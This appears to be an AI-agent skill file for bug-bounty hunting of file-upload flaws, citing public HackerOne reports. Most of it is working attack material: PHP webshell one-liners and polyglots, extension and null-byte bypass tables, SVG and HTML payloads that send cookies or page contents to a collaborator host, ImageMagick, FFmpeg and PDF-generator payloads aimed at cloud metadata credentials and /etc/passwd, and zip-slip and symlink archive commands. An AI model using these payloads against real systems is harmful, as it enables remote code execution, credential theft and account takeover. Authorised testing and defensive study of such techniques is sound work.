---
name: hunt-file-upload
description: "Hunt file upload bugs — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename. Bypass tables (14 techniques): double extension (shell.php.jpg if server checks last ext only), magic bytes spoofing (PNG header on PHP), null byte (shell.php\0.jpg), case (PHP, .Php, .pHP), .htaccess upload to enable execution, SVG with <script>, HTML/SVG XSS, DOCX with embedded XXE, ZIP slip (../../../etc/passwd in archive), polyglot files. Detection: any /upload, /avatar, /profile-picture, /attachment, /import endpoint. Test: upload PHP/JSP/ASPX shells, request via direct URL, check response. Validate: actual code execution (whoami output) for RCE; reflected XSS in profile-photo URL. Use when testing file upload features, avatar/attachment endpoints, import/export functions, XML/DOCX/ZIP processors. Real paid examples."
sources: hackerone_public, cve_database, owasp, public_research
report_count: 23
---

# HUNT-FILE-UPLOAD — Unrestricted / Malicious File Upload

## Content-Type Bypass
```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```
**Spoof the other direction too** — some servers gate on `Content-Type` to decide how a stored
file is *served*. Upload HTML/JS but keep the `Content-Type` the server allowlists, or flip it to
`text/html` so the response renders as a page. BOOTH's header-image upload validated only the
`Content-Type`, so an HTML file with `Content-Type: image/png` (or `text/html`) stored and served
on `s2.booth.pm` → stored XSS (https://hackerone.com/reports/1019425). urbandictionary reflected
the entire POST body for any `*.html` path and forced the response to HTML regardless of the real
content → CSRF-delivered reflected XSS (https://hackerone.com/reports/1237321).

## File Upload Bypass Techniques (14 techniques)

| Attack | How | Prevention |
|---|---|---|
| Extension bypass | `shell.php.jpg`, `shell.pHp`, `shell.php5`, `.phtml`, `.pht`, `.shtml`, `.phar` | Allowlist + extract final extension |
| Null-byte truncation | `shell.asp%00.png` / `shell.php%00.jpg` — server reads `.png` as the ext, OS/parser truncates at `\0` and writes `.asp`/`.php` → RCE (https://hackerone.com/reports/2054184) | Reject on raw bytes, sanitize `\0` |
| Double extension | `shell.jpg.php` | Only allow single extension |
| Recursive-strip | `shell.p.phphp` / `....pphphp` — one-pass `.php` removal collapses back to `.php` | Strip in a loop until stable |
| Trailing char | `shell.php.`, `shell.php%20`, `shell.php%2e` — stripped after validation | Trim then re-validate |
| URL/Unicode-encoded | `shell%2Ephp`, `xC0 x2E` overlong dots — decoded only after the check | Decode before validating |
| MIME spoof | `Content-Type: image/jpeg` with `.php` body (or `text/html` to force render) | Validate magic bytes, not MIME header |
| Magic bytes prefix | Prepend `GIF89a;` to PHP code | Parse whole file, not just header |
| Polyglot | Valid as JPEG and PHP (ExifTool stuffs code in a metadata comment) | Process via image lib, re-encode output |
| SVG JavaScript | `<svg onload>` / `<script>` — served `image/svg+xml`, often skips CSP (https://hackerone.com/reports/1327196) | Sanitize SVG or store off-origin |
| XXE in DOCX | Malicious XML in Office ZIP | Disable external entities |
| ZIP slip | `../../../etc/passwd` in archive | Validate extracted paths |
| Path-traversal filename | `../../../../var/www/x.php` in `filename=`/`originalname` → write outside upload dir (https://hackerone.com/reports/3485343) | Basename-only + UUID names |
| Filename XSS | `"><img src=x onerror=...>.png` — filename stored unescaped, fires when listed (https://hackerone.com/reports/1010466) | HTML-encode filename on output |
| Validation-window race | Request the uploaded file in a tight loop while the server validates / moves / AV-scans it — a brief window serves the malicious file before it is deleted/quarantined. URL-upload variant: server fetches into a pseudo-random temp dir; brute that dir during the fetch window (`uniqid()` class, https://hackerone.com/reports/1350444) | Atomic validate-then-publish; serve from quarantine |
| PUT / WebDAV direct write | `PUT /shell.php` where WebDAV/misconfig allows direct writes (check `OPTIONS` for `Allow: PUT`) | Disable PUT; enforce auth + extension policy on DAV |

## Magic Bytes Reference

| Type | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

## Stored XSS via SVG / HTML
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
  <!-- cookie exfil variant: -->
  <script>fetch('//COLLAB_HOST/?c='+document.cookie)</script>
</svg>
```
Trigger: retrieve the stored file at its **direct URL on the app origin** (`/uploads/x.svg`,
avatar/attachment link) and open it in a tab — SVG served as `image/svg+xml` executes script in
the document context. A chat.line.biz admin opening an uploaded SVG ran the script in their session
→ stored XSS (https://hackerone.com/reports/3008878).

**CSP often does not cover SVG.** Rails applied CSP only to `text/html` responses, not
`image/svg+xml`, so a CSP that blocks inline HTML XSS still let the SVG script run — always re-test
SVG when HTML XSS is CSP-blocked (https://hackerone.com/reports/1327196).

**Upload HTML directly** where the endpoint allows it (support tickets, conversation attachments,
"bug report" forms). An HTML file served inline on the app origin is a full stored-XSS page: Dust's
conversation upload accepted HTML; an admin viewing it ran attacker JS that called the authenticated
API to self-promote to admin → full workspace takeover (https://hackerone.com/reports/3115705).
Blind/stored XSS also reaches **internal staff** — files attached to support/bug-report forms fire
in the agent's authenticated console (https://hackerone.com/reports/1010466,
https://hackerone.com/reports/865354, https://hackerone.com/reports/1850065); use a blind-XSS probe
(xsshunter) in the filename and body.

---

## Techniques From Disclosed Reports (HackerOne)

### Null-byte extension truncation → RCE
Upload `shell.asp%00.png`. The validator sees the trailing allowed `.png`; the file-write layer
(or a C-string path handler) truncates at the `%00`, persisting executable `shell.asp` → ASP code
runs when requested (https://hackerone.com/reports/2054184). Craft the multipart `filename` field
with a literal null byte (`filename="shell.asp\x00.png"`), not just the text `%00`. Works for
`.php`/`.jsp`/`.aspx` too. Signal: the file is reachable at the `.asp`/`.php` URL and executes.

### Extension-check bypass → webshell RCE
Classic avatar/profile-picture and generic upload endpoints that only soft-check the extension:
upload a PHP shell (`<?php system($_GET['c']);?>`) as `shell.phtml`/`.php5`/`.pht`, or as a
polyglot (`GIF89a;<?php ...?>` renamed `.php`). ExpressionEngine let a low-priv user bypass the
upload extension check → arbitrary commands (https://hackerone.com/reports/841397); a site that
accepted PHP as a profile picture gave straight RCE (https://hackerone.com/reports/1164452).
Retrieve/trigger: `GET /uploads/<path>/shell.phtml?c=id` and read the command output in the body.

### Path-traversal filename → arbitrary file write
If the server builds the save path from the client-supplied name (`path.join(root, file.originalname)`
or a `path`/`filename` body param) without stripping `../`, send
`filename="../../../../var/www/html/shell.php"`. jitsi-call-analytics' `/api/v1/uploads/analyze`
wrote anywhere under the storage root unauthenticated (https://hackerone.com/reports/3485343); a
`path` body parameter let an authed user escape to parent dirs
(https://hackerone.com/reports/3384615); Mozilla VPN's hot-reload file fetch traversed to an
arbitrary location → RCE (https://hackerone.com/reports/2995025). Escalate a write into webroot to
RCE, or overwrite config/cron. Signal: file appears outside the per-session UUID dir / overwrites a
known target.

### Predictable upload directory → brute-force to the shell
When the server hides an uploaded file in a "random" directory, check how the name is generated.
concrete5 used PHP `uniqid()` (derived from the current microsecond) for the folder, so the
directory could be computed/brute-forced from the upload timestamp → fetch the planted PHP file →
RCE (https://hackerone.com/reports/1350444). Capture the response time of the upload, then brute the
narrow `uniqid()` keyspace around it. Same move for `tmp`/temp-dir URL-upload races.

### Upload-and-retrieve: confirm the file is actually served
Many "unrestricted upload" findings hinge on proving the stored file is reachable and served with a
dangerous `Content-Type`. Pattern: `POST /upload.php` returns (or implies) a stored path, then
`GET /<path>` serves it back — e.g. upload accessible at `/delete.me`
(https://hackerone.com/reports/698789, https://hackerone.com/reports/698793). DNN's default HTML
editor allowed unauthenticated upload **and overwrite** of existing files → defacement + stored XSS
(https://hackerone.com/reports/3414079). Always fetch the file back and note the response
`Content-Type`/`Content-Disposition` — inline `text/html`/`image/svg+xml` = XSS, executable
extension in webroot = RCE, `attachment` download = malware hosting only.

### JS upload → CSP bypass → script execution
If the app serves user uploads from its own origin and its CSP `script-src 'self'`, an uploaded
`.js` file is a *same-origin* script the CSP trusts. Rocket.Chat's file upload let an attacker host
JS that was then `<script src>`-included, defeating the default CSP → arbitrary script execution
(https://hackerone.com/reports/1380157). Test: upload `x.js`, confirm it is served with a JS-ish
`Content-Type` on-origin, then include it from an injection point.

### PDF with embedded JavaScript (unauth + CORS)
Where uploads are unauthenticated and fronted by a wildcard CORS, any site can silently push files,
including PDFs carrying JavaScript that runs in the viewer
(https://hackerone.com/reports/3765476). Craft a PDF with an OpenAction `/JS`; impact is
XSS/phishing when the PDF is previewed inline on-origin, plus drive-by upload abuse.

### SQLite/JDBC file upload → RCE (connector/ingest surfaces)
Data-ingest features that accept a database file can be RCE primitives: a SQLite DB uploaded through
a JDBC sink, with a JVM-agent JAR stored as a BLOB, loaded as an agent against an unprotected local
Jolokia → RCE on Kafka Connect (https://hackerone.com/reports/1547877). Look at any "import
database / connect data source" upload, not just image/doc uploads.

### Multipart-parser ReDoS (DoS on the upload path itself)
The multipart parser can be the target: a crafted `Content-Disposition`/boundary header triggered
catastrophic backtracking in `Rack::Multipart` → CPU-pinning DoS
(https://hackerone.com/reports/1489141). Send an oversized/pathological multipart header and watch
response latency climb.

### Metadata not stripped → PII/geolocation disclosure
Image uploads that are re-served without stripping EXIF leak the uploader's GPS coordinates and
device data; combined with an IDOR over other users' avatars this exposed exact locations
(https://hackerone.com/reports/906907). Download another user's uploaded image and run `exiftool` —
GPS tags present = finding; chain with any avatar IDOR for impact.

---

## ImageMagick / FFmpeg Exploitation

> The ImageMagick/FFmpeg, Headless-Chrome/PDF, and archive-extraction sections below are
> SSRF sinks **owned by `hunt-ssrf`** — included here only as *upload-delivered* (the payload
> arrives as an uploaded file). Report the SSRF itself under hunt-ssrf; don't double-report.

### ImageMagick SSRF / File Read (ImageTragick family + modern variants)
```bash
# Upload this as a .mvg or rename to .jpg/.png (magic bytes bypass)
# MVG SSRF payload — fetches internal URL during processing
cat > /tmp/ssrf.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'
pop graphic-context
EOF

# SVG SSRF (ImageMagick processes SVG remotely)
cat > /tmp/ssrf.svg << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB_HOST/imagemagick-ssrf" width="200" height="200"/>
</svg>
EOF

# WebP/AVIF processing bugs (modern surface — CVE-2023-4863)
# Upload a crafted WebP file targeting libwebp heap overflow
# Use: https://github.com/mistymntncop/CVE-2023-4863 PoC
```

### FFmpeg SSRF via HLS Playlist
```bash
# FFmpeg processes m3u8 playlists and fetches referenced segments
cat > /tmp/ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
EOF

# Also works with concat demuxer
cat > /tmp/concat.txt << 'EOF'
ffconcat version 1.0
file 'http://COLLAB_HOST/ffmpeg-ssrf'
EOF

# Test: upload .m3u8 or video file to any video processing endpoint
```

---

## Headless Chrome / PDF Generator SSRF

### HTML → PDF Converter Attacks
```bash
# Target: invoice generators, report exporters, screenshot services
# Inject HTML that causes headless Chrome to fetch internal resources

# SSRF via CSS import
PAYLOAD='<html><head><style>@import url("http://169.254.169.254/latest/meta-data/");</style></head><body>test</body></html>'

# SSRF via HTML iframe
PAYLOAD='<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1000" height="1000"></iframe></body></html>'

# Local file read
PAYLOAD='<html><body><iframe src="file:///etc/passwd" width="1000" height="1000"></iframe></body></html>'

# JavaScript execution (if sandbox not enforced)
PAYLOAD='<html><body><script>
fetch("http://COLLAB_HOST/chrome-rce?d=" + encodeURIComponent(document.documentElement.innerHTML));
</script></body></html>'

# Test: submit HTML to any /generate-pdf, /export, /screenshot, /report endpoint
curl -s -X POST "https://$TARGET/api/generate-pdf" \
  -H "Content-Type: application/json" \
  -d "{\"html\": \"$PAYLOAD\"}"
```

---

## Archive Extraction Attacks (Zip Slip / Symlink)

```bash
# Zip Slip — path traversal via archive filenames
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip

# Symlink attack — archive contains symlink to sensitive file
mkdir -p /tmp/sym_attack
ln -s /etc/passwd /tmp/sym_attack/innocent.txt
zip -ry /tmp/symlink.zip /tmp/sym_attack/

# TAR symlink attack
tar --create --file=/tmp/symlink.tar --dereference /tmp/sym_attack/

# Test: upload to any /import, /extract, /unzip endpoint
curl -s -X POST "https://$TARGET/api/import" \
  -F "file=@/tmp/zipslip.zip"
```

---

## Related Skills & Chains

- **`hunt-rce`** — File upload is the most common path to RCE on classic PHP/JSP/ASPX stacks once you find a directly-served upload directory or a deserializer-fed processor. Chain primitive: polyglot `GIF89a;<?php system($_GET['c']);?>` bypasses magic-byte check + `.phtml` extension bypasses allowlist → `GET /uploads/shell.phtml?c=id` → RCE; or PHP `phar://` upload to a sink calling `file_exists()` on the attacker-controlled path → PHP object deserialization → RCE.
- **`hunt-xxe`** — Office formats (DOCX/XLSX/PPTX), SVGs, and SOAP attachments are XML inside a ZIP — every upload-and-parse feature is a latent XXE candidate. Chain primitive: upload DOCX whose `[Content_Types].xml` or `word/document.xml` includes a parameter-entity DTD pointing at attacker-controlled DTD → blind XXE OOB file read → exfil `/etc/passwd` or `web.config` via the document parser.
- **`hunt-xss`** — SVGs, HTML files, and PDFs uploaded then served on the same origin are stored-XSS factories. Chain primitive: upload SVG with `<script>fetch('//attacker/?'+document.cookie)</script>` → victim views attachment at `app.target.com/uploads/x.svg` (same origin, not sandboxed) → cookie theft → ATO via session hijack.
- **`hunt-ssrf`** — Image-processing libraries (ImageMagick, ffmpeg) fetch remote URLs from inside the uploaded file. Chain primitive: upload an SVG/MVG with `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` or ffmpeg `concat:http://internal/...` → SSRF to AWS IMDS → cloud creds; the ImageTragick CVE-2016-3714 family is still alive on legacy farms.
- **`security-arsenal`** — Reach for the file-upload bypass tree: 10-row extension/MIME/magic-byte bypass table (double-ext, null-byte, case variants, `.phtml`/`.phar`/`.php5`/`.pht`, `.htaccess` upload to re-enable handlers, `web.config` upload on IIS), SVG/MVG/SVGZ payloads, DOCX-XXE templates, ZIP-slip path traversal in archives, polyglot generators.
- **`triage-validation`** — Apply the Reproducibility Gate. A file successfully uploaded but never served, never executed, never parsed by anything is not a finding — it's a write-only blob. Critical RCE requires the actual `whoami` round-trip from the uploaded shell; stored XSS requires the popup firing in a victim browser, not just the file existing on disk.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### My ZIP isn't your ZIP: Exploiting Semantic Gaps Between ZIP Parsers (2025)
- **What:** ZIP parser differential attacks — the app's validation reads the ZIP with one parser (central directory) while the extraction uses another (local file headers), letting you hide malicious files the validator doesn't see
- **When to use:** target accepts ZIP uploads (import, bulk upload, document upload, plugin/theme install) — especially when the app validates filenames/extensions before extraction
- **Key insight:** ZIP files have TWO indexes (local headers and central directory) that can disagree — put a benign filename in the central directory (validation reads this) and the malicious filename in the local header (extractor reads this); also: duplicate entries, overlapping offsets, and different compression methods per parser create traversal/overwrite primitives
- URL: https://www.usenix.org/conference/usenixsecurity25/presentation/you

### Breaking Down Multipart Parsers: File upload validation bypass (2024)
- **What:** Bypasses in multipart/form-data parsing — exploiting differences between how the web framework parses the multipart boundary and how the app validates the uploaded file
- **When to use:** any file upload endpoint using `multipart/form-data` — test boundary manipulation, duplicate Content-Disposition headers, mixed-case header names, and filename encoding tricks
- **Key insight:** send duplicate `Content-Disposition` headers with different filenames — the validator reads the first (benign `.jpg`) while the framework stores the file using the second (`.php`); also: boundary padding, line ending variations (CRLF vs LF), and quoted vs unquoted filename fields parse differently across frameworks
- URL: https://blog.sicuranext.com/breaking-down-multipart-parsers-validation-bypass/

### Fickle PDFs: Exploiting browser rendering discrepancies (2024)
- **What:** Browser PDF rendering differences that enable XSS — crafted PDFs that execute JavaScript in some browsers' built-in PDF viewers but not others
- **When to use:** target serves uploaded PDFs on the same origin (not sandboxed via `Content-Disposition: attachment` or a separate domain) — the PDF viewer runs in the page's origin context
- **Key insight:** Chrome's PDF.js viewer executes `app.alert()` / `app.launchURL()` — craft a PDF with JavaScript actions that exfiltrate cookies when opened in the browser's viewer; bypass PDF sanitizers by using lesser-known action types (`OpenAction`, `AA`, `Named`) or incremental updates that overwrite sanitized objects
- URL: https://portswigger.net/research/fickle-pdfs-exploiting-browser-rendering-discrepancies

### ImageMagick Shell injection via PDF password (2020, #8)
- **What:** RCE via ImageMagick's PDF password handling — a crafted PDF with a backtick/dollar command substitution in the password field triggers shell execution during `convert`/`identify`
- **When to use:** target processes uploaded PDFs or images via ImageMagick (common in thumbnail generation, image resizing, document preview) — check if the server uses `convert`, `identify`, or any Magick API
- **Key insight:** ImageMagick passes the PDF password to Ghostscript via a shell command — a filename or PDF metadata containing `` `command` `` or `$(command)` gets executed; payload: upload a PDF whose `/Encrypt` dictionary password value contains `` `id` `` → RCE during thumbnail generation
- URL: https://insert-script.blogspot.com/2020/11/imagemagick-shell-injection-via-pdf.html

### Exploiting XXE in File Upload Functionality (2015, #7)
- **What:** XXE via file upload — any format that wraps XML (DOCX, XLSX, PPTX, SVG, SOAP attachments) is an XXE vector when the server parses the uploaded file
- **When to use:** target accepts Office documents, SVGs, or any XML-based format — always test even if the upload looks like it only stores the file, because thumbnail generators, metadata extractors, and document converters parse the XML
- **Key insight:** rename `.docx` to `.zip`, inject XXE payload into `[Content_Types].xml` or `word/document.xml` with an external entity pointing to Collaborator — if the parser resolves external entities, you get OOB data exfiltration; SVG uploads with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` in the DTD are the quickest test
- URL: https://www.youtube.com/watch?v=ouBwRZJHmmo

### Arbitrary File Upload Tricks In Java (2022)
- **What:** Java-specific file upload bypass techniques — null bytes, path separators, URL encoding, and framework-specific quirks in Spring/Tomcat/Jetty file handling
- **When to use:** target runs Java (Spring Boot, Tomcat, Jetty, WildFly) — test Java-specific bypass payloads that don't work on PHP/Python/Node
- **Key insight:** Java's `File` class on Windows treats `file.jsp::$DATA` as `file.jsp` (NTFS alternate data stream); Tomcat's `DefaultServlet` serves `.jsp` files as static content if the extension is upper-cased or has a trailing dot on Windows; Spring's `MultipartFile.getOriginalFilename()` preserves path separators on some platforms enabling traversal
- URL: https://pyn3rd.github.io/2022/05/07/Arbitrary-File-Upload-Tricks-In-Java/
